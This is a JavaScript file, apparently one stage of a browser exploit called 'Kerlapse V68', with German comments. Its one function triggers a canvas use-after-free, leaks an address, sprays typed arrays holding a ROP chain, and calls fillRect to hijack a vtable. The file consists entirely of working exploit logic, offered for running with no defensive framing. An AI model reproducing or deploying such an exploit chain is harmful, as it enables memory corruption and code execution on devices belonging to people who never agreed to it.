window.runKerlapseV68 = async function() {
    KerUtils.log("Main", "=== STARTING KERLAPSE V68 ===", "info");

    try {
        // --- STAGE 1 & 2: UAF Trigger ---
        KerUtils.log("Stage 1", "Triggering Canvas UAF...", "info");
        for(let i=0; i<50; i++) { let c = document.createElement('canvas'); c.getContext('2d'); }
        
        const canvas = document.createElement('canvas');
        canvas.width = 768; canvas.height = 768;
        document.body.appendChild(canvas);

        let staleWrapper = null;
        try {
            canvas.getContext('bitmaprenderer', {
                get alpha() {
                    staleWrapper = canvas.getContext('2d');
                    staleWrapper.lineWidth = 11.110011;
                    return false;
                }
            });
        } catch (e) { KerUtils.log("Stage 1", "UAF Ex: " + e.message, "error"); }
        
        if (!staleWrapper) throw new Error("UAF failed.");
        await new Promise(r => setTimeout(r, 150));
        KerUtils.log("Stage 2", "UAF Triggered. Overlap set.", "success");

        // --- STAGE 3: Addrof Leak ---
        let structArr = KerRop.buildStruct(KerOffsets.TARGET_WRITE);
        let structAddress = await KerAddrof.leakAddress(staleWrapper, structArr);
        
        if (structAddress === '0x0') {
            KerUtils.log("Stage 3", "WARNING: Struct address leak failed. Exploit may survive.", "error");
        }

        // --- STAGE 4 & 5: ROP Chain & Spray ---
        let ropChain = KerRop.buildChain(structAddress);
        KerUtils.log("Stage 4", `Spraying ${KerOffsets.SPRAY_COUNT} arrays (Size: ${KerOffsets.ARRAY_ELEMENTS} qwords)...`, "info");
        
        let spray = [];
        for (let i = 0; i < KerOffsets.SPRAY_COUNT; i++) {
            let arr = new BigUint64Array(KerOffsets.ARRAY_ELEMENTS);
            // Array mit der ROP Chain füllen
            arr.set(ropChain, 0); 
            spray.push(arr);
        }

        // --- STAGE 6: The Trigger ---
        KerUtils.log("Stage 6", "Triggering VTable Hijack via fillRect()...", "warn");
        
        // Wenn der Spray erfolgreich war, zeigt der VTable-Pointer nun auf ropChain
        staleWrapper.fillRect(0, 0, 10, 10);
        
        // Wenn wir hier ankommen, hat der Hijack nicht funktioniert
        KerUtils.log("Stage 6", "SURVIVED: VTable Hijack failed.", "error");

    } catch(e) {
        KerUtils.log("FATAL", e.message, "error");
    }
};
